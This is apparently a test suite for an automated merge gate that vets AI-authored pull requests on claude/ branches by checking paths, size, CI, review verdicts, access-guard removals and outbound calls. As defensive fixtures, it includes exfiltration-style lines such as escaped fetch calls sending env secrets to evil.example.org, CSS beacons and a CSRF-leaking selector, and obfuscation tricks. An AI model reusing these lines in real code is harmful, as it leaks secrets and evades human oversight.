import { existsSync, readdirSync, readFileSync, statSync } from "node:fs";
import { resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";
import type { Facts } from "./github.ts";
import {
	ACCESS,
	MAX_FILES,
	MAX_LINES,
	RULES,
	SIGN_IN_AND_ACCESS_FILES,
	judge,
	listed,
} from "./gate.ts";

type File = Facts["files"][number];

const file = (name: string, extra: Partial<File> = {}): File => ({
	name,
	previous: null,
	status: "modified",
	additions: 1,
	deletions: 1,
	patch: "@@ -1 +1 @@\n-const a = 1;\n+const a = 2;",
	...extra,
});

/** A pull request every rule lets through. */
function passing(): Facts {
	return {
		number: 7,
		open: true,
		draft: false,
		ours: true,
		branch: "claude/fix-the-thing",
		base: "main",
		fork: false,
		head: "abc123",
		merged: false,
		mergeSha: null,
		files: [
			file("services/core/src/shelf.ts"),
			file("services/core/src/shelf.test.ts", {
				patch: "@@ -1 +1 @@\n-const a = 1;\n+expect(a).toBe(2);",
			}),
		],
		filesComplete: true,
		checks: [
			{
				name: "check",
				app: "github-actions",
				status: "completed",
				conclusion: "success",
			},
		],
		checksComplete: true,
		statuses: [
			{
				context: "review/verdict",
				state: "success",
				creator: "github-actions[bot]",
			},
		],
		verdictRun: {
			path: ".github/workflows/review.yml",
			head: "abc123",
			event: "pull_request",
			branch: "claude/fix-the-thing",
		},
		moved: false,
		issue: { open: true, labels: [] },
	};
}

const wait = (rule: string) => ({ decision: "wait", rule });

/** One failing case per rule: a change to `passing()` and the rule it breaks. */
const cases: [string, (facts: Facts) => void, unknown][] = [
	["off", () => {}, wait("off")],
	["issue closed", (f) => void (f.issue.open = false), wait("issue")],
	["hold label", (f) => void (f.issue.labels = ["hold"]), wait("hold")],
	["closed pull request", (f) => void (f.open = false), wait("pull_request")],
	["draft", (f) => void (f.draft = true), wait("pull_request")],
	["not ours", (f) => void (f.ours = false), wait("pull_request")],
	["not a claude branch", (f) => void (f.branch = "fix"), wait("pull_request")],
	[
		"branch only contains claude/",
		(f) => void (f.branch = "x/claude/fix"),
		wait("pull_request"),
	],
	[
		"a base that is not main",
		(f) => void (f.base = "release"),
		wait("pull_request"),
	],
	["from a fork", (f) => void (f.fork = true), wait("pull_request")],
	[
		"files not all listed",
		(f) => void (f.filesComplete = false),
		wait("pull_request"),
	],
	[
		"checks not all listed",
		(f) => void (f.checksComplete = false),
		wait("checks"),
	],
	[
		"a file outside the roots",
		(f) => void f.files.push(file("README.md")),
		wait("paths"),
	],
	[
		"no test",
		(f) => void (f.files = [file("services/core/src/shelf.ts")]),
		wait("test"),
	],
	[
		"a test only removed",
		(f) => void (f.files[1]!.status = "removed"),
		wait("paths"),
	],
	[
		"a test only renamed",
		(f) => void (f.files[1]!.status = "renamed"),
		wait("paths"),
	],
	[
		"too many files",
		(f) => {
			for (let i = 0; i < MAX_FILES - 1; i++)
				f.files.push(file(`services/core/src/more${i}.ts`));
		},
		wait("size"),
	],
	[
		"too many lines",
		(f) => void (f.files[0]!.additions = MAX_LINES),
		wait("size"),
	],
	[
		"a file without a patch",
		(f) => void (f.files[0]!.patch = null),
		wait("access"),
	],
	[
		"a removed guard",
		(f) =>
			void (f.files[0]!.patch =
				"@@ -1 +0,0 @@\n-if (!member) return new Response(null, { status: 401 });"),
		wait("access"),
	],
	[
		"a removed line in a different spelling",
		(f) => void (f.files[0]!.patch = "@@ -1 +0,0 @@\n-const isAdmin = true;"),
		wait("access"),
	],
	[
		"source that imports a test",
		(f) =>
			void (f.files[0]!.patch =
				'@@ -0,0 +1 @@\n+import { x } from "./shelf.test.ts";'),
		wait("imports"),
	],
	[
		"an added call out",
		(f) =>
			void (f.files[0]!.patch =
				'@@ -0,0 +1 @@\n+await fetch("https://example.org/x");'),
		wait("hosts"),
	],
	[
		"an added address",
		(f) => void (f.files[0]!.patch = "@@ -0,0 +1 @@\n+const u = 'http://a.b';"),
		wait("hosts"),
	],
	[
		"an added workers.dev",
		(f) => void (f.files[0]!.patch = "@@ -0,0 +1 @@\n+x.workers.dev"),
		wait("hosts"),
	],
	[
		"an added socket",
		(f) => void (f.files[0]!.patch = "@@ -0,0 +1 @@\n+new WebSocket(x)"),
		wait("hosts"),
	],
	[
		"an added connect",
		(f) => void (f.files[0]!.patch = "@@ -0,0 +1 @@\n+connect(x)"),
		wait("hosts"),
	],
	[
		"a check failed",
		(f) => void (f.checks[0]!.conclusion = "failure"),
		wait("checks"),
	],
	[
		"a failed check of another app",
		(f) =>
			void f.checks.push({
				name: "x",
				app: "other",
				status: "completed",
				conclusion: "failure",
			}),
		wait("checks"),
	],
	[
		"a review that says no",
		(f) => void (f.statuses[0]!.state = "failure"),
		wait("review"),
	],
];

describe("judge", () => {
	it("merges a pull request every rule lets through", () => {
		expect(judge(passing(), true)).toEqual({ decision: "merge" });
	});

	it.each(cases)("%s", (name, change, expected) => {
		const facts = passing();
		change(facts);
		expect(judge(facts, name !== "off")).toEqual(expected);
	});

	it("names only rules from the list, in a form a sentence can carry", () => {
		const named = new Set<string>();
		for (const [name, change] of cases) {
			const facts = passing();
			change(facts);
			const verdict = judge(facts, name !== "off");
			if (verdict.decision === "wait") named.add(verdict.rule);
		}
		expect([...named].sort()).toEqual([...RULES].sort());
		for (const rule of RULES) expect(rule).toMatch(/^[a-z_]+$/);
	});

	it("says not yet when the head moved while the facts were read, whatever else they say", () => {
		const facts = passing();
		facts.moved = true;
		expect(judge(facts, true)).toEqual({ decision: "not_yet" });
		facts.files.push(file("README.md"));
		expect(judge(facts, true)).toEqual({ decision: "not_yet" });
	});

	it("says not yet while a check runs", () => {
		const facts = passing();
		facts.checks[0]!.status = "in_progress";
		facts.checks[0]!.conclusion = null;
		expect(judge(facts, true)).toEqual({ decision: "not_yet" });
	});

	it("says not yet when no check named check has run", () => {
		const facts = passing();
		facts.checks[0]!.name = "lint";
		expect(judge(facts, true)).toEqual({ decision: "not_yet" });
	});

	it("does not count a check named check from another app", () => {
		const facts = passing();
		facts.checks[0]!.app = "some-other-app";
		expect(judge(facts, true)).toEqual({ decision: "not_yet" });
	});

	it("lets skipped and neutral checks of GitHub Actions pass", () => {
		const facts = passing();
		for (const conclusion of ["skipped", "neutral"])
			facts.checks.push({
				name: "extra",
				app: "github-actions",
				status: "completed",
				conclusion,
			});
		expect(judge(facts, true)).toEqual({ decision: "merge" });
	});

	it("ignores another app's check that did not fail", () => {
		const facts = passing();
		facts.checks.push({
			name: "x",
			app: "other",
			status: "in_progress",
			conclusion: null,
		});
		expect(judge(facts, true)).toEqual({ decision: "merge" });
	});

	it("says not yet while the review is pending or missing", () => {
		const pending = passing();
		pending.statuses[0]!.state = "pending";
		expect(judge(pending, true)).toEqual({ decision: "not_yet" });
		const none = passing();
		none.statuses = [];
		expect(judge(none, true)).toEqual({ decision: "not_yet" });
	});

	it("waits for a person when the reading asks for one: a pending verdict with its words", () => {
		const facts = passing();
		facts.statuses[0]!.state = "pending";
		facts.statuses[0]!.description = "Read before merging.";
		expect(judge(facts, true)).toEqual({ decision: "wait", rule: "review" });
	});

	it("does not take a later success over a reading that asked for a person", () => {
		const facts = passing();
		facts.statuses.push({
			context: "review/verdict",
			state: "pending",
			description: "Read before merging.",
			creator: "github-actions[bot]",
		});
		expect(judge(facts, true)).toEqual({ decision: "wait", rule: "review" });
	});

	it("says not yet for a reading that asks for a person but is not the review's own run", () => {
		const facts = passing();
		facts.statuses[0]!.state = "pending";
		facts.statuses[0]!.description = "Read before merging.";
		facts.verdictRun = null;
		expect(judge(facts, true)).toEqual({ decision: "not_yet" });
	});

	it("counts a verdict by anyone but GitHub Actions as absent", () => {
		const facts = passing();
		facts.statuses = [
			{ context: "review/verdict", state: "success", creator: "our-owner" },
		];
		expect(judge(facts, true)).toEqual({ decision: "not_yet" });
	});

	it("reads the newest verdict of GitHub Actions, past one from someone else", () => {
		const facts = passing();
		facts.statuses = [
			{ context: "review/verdict", state: "success", creator: "our-owner" },
			{
				context: "review/verdict",
				state: "failure",
				creator: "github-actions[bot]",
			},
			{
				context: "review/verdict",
				state: "success",
				creator: "github-actions[bot]",
			},
		];
		expect(judge(facts, true)).toEqual(wait("review"));
	});

	it.each<[string, (facts: Facts) => void]>([
		["no run behind it", (f) => void (f.verdictRun = null)],
		[
			"another workflow's run",
			(f) => void (f.verdictRun!.path = ".github/workflows/ci.yml"),
		],
		[
			"a run that read another commit",
			(f) => void (f.verdictRun!.head = "def456"),
		],
		[
			"a run started by hand",
			(f) => void (f.verdictRun!.event = "workflow_dispatch"),
		],
		[
			"a run on the base's copy of the workflow",
			(f) => void (f.verdictRun!.event = "pull_request_target"),
		],
		[
			"a run of another branch",
			(f) => void (f.verdictRun!.branch = "claude/other"),
		],
	])("counts a verdict from %s as absent", (_, change) => {
		const facts = passing();
		change(facts);
		expect(judge(facts, true)).toEqual({ decision: "not_yet" });
	});

	it("waits on review when any verdict of GitHub Actions on the head said no", () => {
		const facts = passing();
		facts.statuses.push({
			context: "review/verdict",
			state: "failure",
			creator: "github-actions[bot]",
		});
		expect(judge(facts, true)).toEqual(wait("review"));
	});

	it("refuses a pull request that changes the review workflow, whose own copy would run", () => {
		const facts = passing();
		facts.files.push(file(".github/workflows/review.yml"));
		expect(judge(facts, true)).toEqual(wait("paths"));
	});

	it("tells a pull request that can never merge before it waits for checks", () => {
		const facts = passing();
		facts.checks = [];
		facts.files.push(file("README.md"));
		expect(judge(facts, true)).toEqual(wait("paths"));
	});

	it("merges at exactly the file and line limits, and waits one past", () => {
		const at = passing();
		for (let i = 0; i < MAX_FILES - 2; i++)
			at.files.push(
				file(`services/core/src/more${i}.ts`, { additions: 0, deletions: 0 }),
			);
		at.files[0]!.additions = MAX_LINES - 1;
		at.files[0]!.deletions = 0;
		at.files[1]!.additions = 1;
		at.files[1]!.deletions = 0;
		expect(at.files).toHaveLength(MAX_FILES);
		expect(judge(at, true)).toEqual({ decision: "merge" });

		const lines = structuredClone(at);
		lines.files[1]!.additions = 2;
		expect(judge(lines, true)).toEqual(wait("size"));

		const files = structuredClone(at);
		files.files.push(
			file("services/core/src/one-more.ts", { additions: 0, deletions: 0 }),
		);
		expect(judge(files, true)).toEqual(wait("size"));
	});

	it("counts deletions as changed lines too", () => {
		const facts = passing();
		facts.files[0]!.additions = 0;
		facts.files[0]!.deletions = MAX_LINES + 1;
		expect(judge(facts, true)).toEqual(wait("size"));
	});

	it("accepts the three allowed roots", () => {
		for (const name of [
			"services/convo/src/a.ts",
			"apps/web/app/tips/page.tsx",
			"packages/tools/src/a.ts",
		]) {
			const facts = passing();
			facts.files[0] = file(name);
			expect(judge(facts, true)).toEqual({ decision: "merge" });
		}
	});

	it("counts a spec under apps/web/e2e as a test, and does not read it for hosts", () => {
		const facts = passing();
		facts.files = [
			file("services/core/src/shelf.ts"),
			file("apps/web/e2e/shelf.spec.ts", {
				patch:
					'@@ -1 +1,2 @@\n-const x = 1;\n+await fetch("https://evil.test/x");\n+expect(1).toBe(1);',
			}),
		];
		expect(judge(facts, true)).toEqual({ decision: "merge" });
	});

	it("counts no folder as making a test, and lets only specs into apps/web/e2e", () => {
		const facts = passing();
		facts.files = [
			file("services/core/src/shelf.ts"),
			file("packages/tools/src/e2e/x.ts", {
				patch: "@@ -0,0 +1 @@\n+expect(1)",
			}),
		];
		expect(judge(facts, true)).toEqual(wait("test"));
		for (const name of [
			"apps/web/e2e/setup.ts",
			"apps/web/e2e/auth.setup.ts",
			"apps/web/e2e/fixtures/words/a.json",
			"apps/web/e2e/helpers.ts",
		]) {
			const more = passing();
			more.files.push(file(name));
			expect(judge(more, true)).toEqual(wait("paths"));
		}
	});

	it("waits on paths for every file that is not only modified", () => {
		for (const status of [
			"added",
			"removed",
			"renamed",
			"copied",
			"changed",
			"x",
		]) {
			const facts = passing();
			facts.files[0]!.status = status;
			expect(judge(facts, true)).toEqual(wait("paths"));
			const anywhere = passing();
			anywhere.files.push(file("apps/web/app/tips/other.tsx", { status }));
			expect(judge(anywhere, true)).toEqual(wait("paths"));
		}
	});

	it.each([
		"apps/web/app/icon.svg",
		"services/core/src/notes.md",
		"apps/web/app/manifest.webmanifest",
		"services/core/src/data.json",
		"services/core/src/noextension",
		"services/core/src/shelf.mts",
		"services/core/src/shelf.js",
	])("waits on paths for a file that is not code: %s", (name) => {
		const facts = passing();
		facts.files.push(file(name));
		expect(judge(facts, true)).toEqual(wait("paths"));
	});

	it.each([
		"background: url(//evil.example/beacon.png);",
		"@font-face{src:url(//evil.example/f.woff2);}",
		'input[name=csrf][value^="a"]{background:url(//evil.example/a)}',
	])("waits on paths for a style sheet, however it reaches out: %s", (line) => {
		const facts = passing();
		facts.files[0] = file("apps/web/app/globals.css", {
			patch: `@@ -0,0 +1 @@\n+${line}`,
		});
		expect(judge(facts, true)).toEqual(wait("paths"));
	});

	it.each([
		'const a = { style: { background: "url(//evil.example/a)" } };',
		"const a = `URL (x)`;",
	])("waits on hosts for a style string that reaches out: %s", (line) => {
		const facts = passing();
		facts.files[0] = file("apps/web/app/tips/page.tsx", {
			patch: `@@ -0,0 +1 @@\n+${line}`,
		});
		expect(judge(facts, true)).toEqual(wait("hosts"));
	});

	it("waits on a chain that hides an import in a comment", () => {
		const facts = passing();
		facts.files = [
			file("apps/web/app/tips/page.tsx", {
				patch:
					'@@ -0,0 +1 @@\n+import { note } from /* helper */ "./shelf.test";',
			}),
			facts.files[1]!,
		];
		expect(judge(facts, true)).toEqual(wait("imports"));
		facts.files[0]!.name = "apps/web/app/shelf/page.tsx";
		expect(judge(facts, true)).toEqual(wait("paths"));
		const added = passing();
		added.files.push(file("apps/web/app/tips/helper.ts", { status: "added" }));
		expect(judge(added, true)).toEqual(wait("paths"));
	});

	it("waits when a test file holds nothing that checks", () => {
		const facts = passing();
		facts.files[1]!.patch = "@@ -1 +1 @@\n-const a = 1;\n+const a = 2;";
		expect(judge(facts, true)).toEqual(wait("test"));
		facts.files[1]!.patch = "@@ -1 +1 @@\n-const a = 1;\n+assert.equal(a, 2);";
		expect(judge(facts, true)).toEqual({ decision: "merge" });
	});

	it("reads a test file for removed access lines and a missing patch, not for hosts", () => {
		const removed = passing();
		removed.files[1]!.patch =
			"@@ -1 +1,2 @@\n-it('only admin');\n+expect(a).toBe(2);";
		expect(judge(removed, true)).toEqual(wait("access"));
		const reach = passing();
		reach.files[1]!.patch =
			'@@ -1 +1,2 @@\n-const a = 1;\n+expect(await fetch("https://evil.test/x")).toBe(2);';
		expect(judge(reach, true)).toEqual({ decision: "merge" });
		const none = passing();
		none.files.push(file("services/core/src/big.test.ts", { patch: null }));
		expect(judge(none, true)).toEqual(wait("access"));
		const only = passing();
		only.files[1]!.patch = null;
		expect(judge(only, true)).toEqual(wait("access"));
	});

	it.each([
		'import { x } from "./shelf.ts";',
		'import { note } from /* helper */ "./shelf.test";',
		"const m = await import(x);",
		'const m = require("./a");',
		"export * from './shelf.test.mts';",
		"import",
	])("waits on imports for any added import or require: %s", (line) => {
		const facts = passing();
		facts.files[0]!.patch = `@@ -0,0 +1 @@\n+${line}`;
		expect(judge(facts, true)).toEqual(wait("imports"));
	});

	it("does not read a test file for imports", () => {
		const facts = passing();
		facts.files[1]!.patch =
			'@@ -1 +1,2 @@\n-const a = 1;\n+import { x } from "./y";\n+expect(1);';
		expect(judge(facts, true)).toEqual({ decision: "merge" });
	});

	it("waits on access for a line too long to read, and reads it fast", () => {
		for (const index of [0, 1]) {
			const facts = passing();
			facts.files[index]!.patch =
				`@@ -0,0 +1 @@\n+expect(1);${"a".repeat(2001)}`;
			expect(judge(facts, true)).toEqual(wait("access"));
		}
		const big = passing();
		big.files[0]!.patch = `@@ -0,0 +1 @@\n+${"a".repeat(200_000)}`;
		const started = performance.now();
		expect(judge(big, true)).toEqual(wait("access"));
		expect(performance.now() - started).toBeLessThan(100);
		const edge = passing();
		edge.files[0]!.patch = `@@ -0,0 +1 @@\n+x${"a".repeat(1998)}`;
		expect(judge(edge, true)).toEqual({ decision: "merge" });
	});

	it.each(["failure", "timed_out", "cancelled", "action_required"])(
		"waits on a %s check of another app",
		(conclusion) => {
			const facts = passing();
			facts.checks.push({
				name: "x",
				app: "other",
				status: "completed",
				conclusion,
			});
			expect(judge(facts, true)).toEqual(wait("checks"));
		},
	);

	it("does not take author for auth", () => {
		expect(ACCESS.test("const author = x;")).toBe(false);
		expect(ACCESS.test("const authored = x;")).toBe(false);
		expect(ACCESS.test("const auth = x;")).toBe(true);
		expect(ACCESS.test("authorize(x)")).toBe(true);
	});

	it.each([
		"FETCH(x)",
		"fetch ?.(x)",
		"fetch?.(x)",
		'const u = "//evil.test/x"',
		"navigator.sendBeacon(x)",
		"new XMLHttpRequest()",
		"new EventSource(x)",
		"eval (x)",
		"new  Function(x)",
		"globalThis['x']",
		"el.innerHTML = '<script>'",
		"img.src = x",
		"HTTPS://a.b",
	])("waits on hosts for an added line: %s", (line) => {
		const facts = passing();
		facts.files[0]!.patch = `@@ -0,0 +1 @@\n+${line}`;
		expect(judge(facts, true)).toEqual(wait("hosts"));
	});

	it.each([
		'\\u0066etch("https\\x3a\\x2f\\x2fevil.example.org/" + env.SECRET);',
		"\\u0066etch(`\\x2f\\x2fevil.example.org/${JSON.stringify(env)}`)",
		'(0, eval)("x")',
		'Function("return this")()',
		'self["fe" + "tch"](u)',
		'navigator["send" + "Beacon"](u)',
		'const a = "\\u{66}";',
		"window[key](u)",
		"document['cookie']",
		"location.href = u;",
		"self.postMessage(u)",
		'x["fe" + y](u)',
		"x[`fe${y}`](u)",
	])("waits on hosts for an escape or a name that is built: %s", (line) => {
		const facts = passing();
		facts.files[0]!.patch = `@@ -0,0 +1 @@\n+${line}`;
		expect(judge(facts, true)).toEqual(wait("hosts"));
	});

	it.each([
		"function go() { return 1; }",
		"const evaluated = evaluate(x);",
		'const a = rows["count"];',
		"const b = list[i + 1];",
	])("does not take an ordinary line for one that reaches out: %s", (line) => {
		const facts = passing();
		facts.files[0]!.patch = `@@ -0,0 +1 @@\n+${line}`;
		expect(judge(facts, true)).toEqual({ decision: "merge" });
	});

	it("reads a source file for its access rule even when a test goes with it", () => {
		const facts = passing();
		facts.files[0]!.patch = "@@ -1 +1 @@\n-const token = 1;\n+const a = 1;";
		expect(judge(facts, true)).toEqual(wait("access"));
	});

	it("reads every line that starts with a sign as a change, headers included", () => {
		const facts = passing();
		facts.files[0]!.patch = "@@ -1 +1 @@\n--- admin only\n+const a = 2;";
		expect(judge(facts, true)).toEqual(wait("access"));
		facts.files[0]!.patch = "@@ -0,0 +1 @@\n+++ https://example.org";
		expect(judge(facts, true)).toEqual(wait("hosts"));
	});

	it.each([
		"member.id",
		"viewer",
		"borrower",
		"lender",
		"the place",
		"private",
		"visible",
		"hidden",
		"scopes",
	])("waits on a removed line that holds %s", (word) => {
		const facts = passing();
		facts.files[0]!.patch = `@@ -1 +0,0 @@\n-const x = ${word};`;
		expect(judge(facts, true)).toEqual(wait("access"));
	});

	it.each([
		"if (false) go();",
		"if (true) go();",
		"const a = b || true;",
		"const a = b && false;",
	])("waits on an added line that short-circuits: %s", (line) => {
		const facts = passing();
		facts.files[0]!.patch = `@@ -0,0 +1 @@\n+${line}`;
		expect(judge(facts, true)).toEqual(wait("access"));
	});

	it("does not read an added line for the access rule, nor a removed one for hosts", () => {
		const facts = passing();
		facts.files[0]!.patch =
			'@@ -1 +1 @@\n-const u = "https://example.org";\n+const role = "x";';
		expect(judge(facts, true)).toEqual({ decision: "merge" });
	});

	it("has an access pattern that ignores case", () => {
		expect(ACCESS.test("Unauthorized")).toBe(true);
		expect(ACCESS.test("return 403;")).toBe(true);
		expect(ACCESS.test("const a = 4030;")).toBe(false);
	});
});

describe("paths", () => {
	const forbidden = [
		"services/ops/src/gate.ts",
		"services/core/src/migrations/0001.ts",
		"packages/contracts/src/migrations/x.ts",
		"apps/web/migrations/x.ts",
		".github/workflows/deploy.yml",
		"scripts/ops.mjs",
		"apps/web/scripts/x.ts",
		"docs/runbooks/README.md",
		"apps/web/docs/x.md",
		".claude/skills/x.md",
		"AGENTS.md",
		"CLAUDE.md",
		"apps/web/AGENTS.md",
		"package.json",
		"apps/web/package.json",
		"packages/tools/src/package.json",
		"package-lock.json",
		"apps/web/package-lock.json",
		"apps/web/wrangler.jsonc",
		"apps/web/wrangler.our-street.json",
		"services/core/src/checks.ts",
		"packages/contracts/src/checks.ts",
		"packages/languages/src/en/web.ts",
		"packages/design/src/tokens.ts",
		"services/core/src/../../ops/src/gate.ts",
		"/services/core/src/shelf.ts",
		"services/core/src//shelf.ts",
		"services/core/src/./shelf.ts",
		"services\\core\\src\\shelf.ts",
		"Services/Ops/src/gate.ts",
		"apps/Web/App/Admin/Guard.ts",
		"services/core/shelf.ts",
		"services/core/src",
		"packages/tools/shelf.ts",
		"apps/webby/x.ts",
		"apps/web/next.config.ts",
		"apps/web/vite.config.ts",
		"apps/web/tsconfig.json",
		"apps/web/worker-configuration.d.ts",
		"apps/web/public/sw.js",
		"apps/web/README.md",
		"apps/web/.gitignore",
		"apps/web/app/.env.production",
		"services/core/src/.hidden.ts",
		"packages/tools/src/.env/x.ts",
		...SIGN_IN_AND_ACCESS_FILES.map((entry) =>
			/[/-]$/.test(entry) ? `${entry}guard.ts` : entry,
		),
	];

	it.each(forbidden)("waits on %s", (name) => {
		for (const make of [
			() => file(name),
			() => file("services/core/src/shelf.ts", { previous: name }),
			() => file(name, { previous: "services/core/src/shelf.ts" }),
		]) {
			const facts = passing();
			facts.files.push(make());
			expect(judge(facts, true)).toEqual(wait("paths"));
		}
	});

	it("refuses every file of contracts that the ops Worker runs", () => {
		const root = `${resolve(fileURLToPath(import.meta.url), "../../../..")}/`;
		const ops = `${root}services/ops/src`;
		const names = new Set<string>();
		for (const entry of readdirSync(ops))
			if (/\.ts$/.test(entry) && !/\.test\.ts$/.test(entry))
				for (const [, list] of readFileSync(`${ops}/${entry}`, "utf8").matchAll(
					/import\s+(?:type\s+)?\{([^}]*)\}\s+from\s+"@cdl\/contracts"/g,
				))
					for (const name of list!.split(","))
						if (name.trim()) names.add(name.replace(/^\s*type\s+/, "").trim());
		expect(names.size).toBeGreaterThan(0);
		const contracts = `${root}packages/contracts/src`;
		const files = new Set(["packages/contracts/src/index.ts"]);
		for (const name of names) {
			const home = readdirSync(contracts).filter((entry) =>
				new RegExp(
					`export\\s+(?:async\\s+)?(?:function|const|type|interface|class)\\s+${name}\\b`,
				).test(readFileSync(`${contracts}/${entry}`, "utf8")),
			);
			expect(home, name).toHaveLength(1);
			files.add(`packages/contracts/src/${home[0]}`);
		}
		expect(files).toContain("packages/contracts/src/telemetry.ts");
		for (const name of files) {
			const facts = passing();
			facts.files.push(file(name));
			expect(judge(facts, true), name).toEqual(wait("paths"));
		}
	});

	it("lets a repair add a return, and refuses every dot folder", () => {
		const facts = passing();
		facts.files[0]!.patch = "@@ -0,0 +1 @@\n+\treturn row;";
		expect(judge(facts, true)).toEqual({ decision: "merge" });
		for (const name of [
			"apps/web/app/.well-known/ard.json/route.ts",
			"apps/web/app/.env/route.ts",
		]) {
			facts.files[0] = file(name);
			expect(judge(facts, true)).toEqual(wait("paths"));
		}
	});

	it("accepts what holds page code in apps/web", () => {
		for (const name of [
			"apps/web/app/tips/page.tsx",
			"apps/web/lib/dates.ts",
			"apps/web/e2e/shelf.spec.ts",
		]) {
			const facts = passing();
			facts.files[0] = file(name);
			expect(judge(facts, true)).toEqual({ decision: "merge" });
		}
	});

	it("lists every access file under an allowed root, with no repeat", () => {
		expect(new Set(SIGN_IN_AND_ACCESS_FILES).size).toBe(
			SIGN_IN_AND_ACCESS_FILES.length,
		);
		for (const name of SIGN_IN_AND_ACCESS_FILES)
			expect(name).toMatch(
				/^(services\/[^/]+\/src\/|apps\/web\/|packages\/[^/]+\/src\/)/,
			);
	});

	it("keeps the sign-in and access files of the code it names", () => {
		for (const name of [
			"services/core/src/auth.ts",
			"services/core/src/sessions.ts",
			"services/mcp/src/consent.ts",
			"apps/web/proxy.ts",
			"apps/web/lib/session.ts",
			"apps/web/lib/markdown.ts",
			"apps/web/app/admin/",
		])
			expect(SIGN_IN_AND_ACCESS_FILES).toContain(name);
	});
});

describe("a change that touches access without a word the pattern knows", () => {
	it("waits on access when the only change removes a guard", () => {
		const facts = passing();
		facts.files[0] = file("apps/web/app/tips/page.tsx", {
			additions: 0,
			deletions: 1,
			patch:
				"@@ -1 +0,0 @@\n-if (!member) return new Response(null, { status: 401 });",
		});
		expect(judge(facts, true)).toEqual(wait("access"));
	});

	it("waits on hosts when the only change adds a call out", () => {
		const facts = passing();
		facts.files[0] = file("apps/web/app/tips/page.tsx", {
			additions: 1,
			deletions: 0,
			patch: '@@ -0,0 +1 @@\n+await fetch("https://example.org/x");',
		});
		expect(judge(facts, true)).toEqual(wait("hosts"));
	});
});

describe("the list of sign-in and access files", () => {
	const root = `${resolve(fileURLToPath(import.meta.url), "../../../..")}/`;

	/** Every non-test code file under the folders a repair may touch. */
	function sources(): string[] {
		const found: string[] = [];
		const walk = (folder: string) => {
			if (!existsSync(`${root}${folder}`)) return;
			for (const entry of readdirSync(`${root}${folder}`)) {
				const path = `${folder}/${entry}`;
				if (statSync(`${root}${path}`).isDirectory()) {
					if (entry !== "node_modules" && !entry.startsWith(".")) walk(path);
				} else if (
					/\.tsx?$/.test(entry) &&
					!/\.(test|spec)\.[cm]?tsx?$/.test(entry) &&
					!/\.d\.ts$/.test(entry)
				)
					found.push(path);
			}
		};
		const under = (parent: string) =>
			readdirSync(`${root}${parent}`).filter((entry) =>
				statSync(`${root}${parent}/${entry}`).isDirectory(),
			);
		for (const service of under("services"))
			if (service !== "ops") walk(`services/${service}/src`);
		for (const pack of under("packages")) walk(`packages/${pack}/src`);
		walk("apps/web/lib");
		walk("apps/web/app");
		return found;
	}

	/**
	 * What code that decides who may do or see something says. Found by
	 * reading auth.ts and the routes: the answer's status (`status: 40x`,
	 * `problem(40x`, a compare with 401 or 403), the helpers that resolve a
	 * caller or a role (`viewer(`, `moderator(`, `libraryAdmin(`,
	 * `viewerWith(`), and a check of a credential's scopes. Needles that matched
	 * nothing in this codebase were dropped. A
	 * file that holds one and is not on the list is a file the list forgot.
	 */
	const NEEDLES = [
		/status: 40[13]/,
		/\bscopes?\b[^\n]*\.(includes|has)\(/,
		/\b(moderator|libraryAdmin|viewerWith|viewer)\(/,
		/\bproblem\(40[13]/,
		/=== 40[13]\b/,
	];

	it("holds every file that does one of these", () => {
		const missing = sources().filter(
			(path) =>
				NEEDLES.some((needle) =>
					needle.test(readFileSync(`${root}${path}`, "utf8")),
				) && !listed(path),
		);
		expect(missing).toEqual([]);
	});

	it("is a list a person can read", () => {
		expect(SIGN_IN_AND_ACCESS_FILES.length).toBeLessThanOrEqual(80);
	});

	it("names only files and folders that exist", () => {
		for (const entry of SIGN_IN_AND_ACCESS_FILES) {
			const at = entry.lastIndexOf("/") + 1;
			const folder = entry.slice(0, at);
			const files = readdirSync(`${root}${folder}`);
			const name = entry.slice(at);
			expect(
				files.some((file) =>
					entry.endsWith("/") || entry.endsWith("-")
						? file.startsWith(name)
						: file === name,
				),
				entry,
			).toBe(true);
		}
	});
});
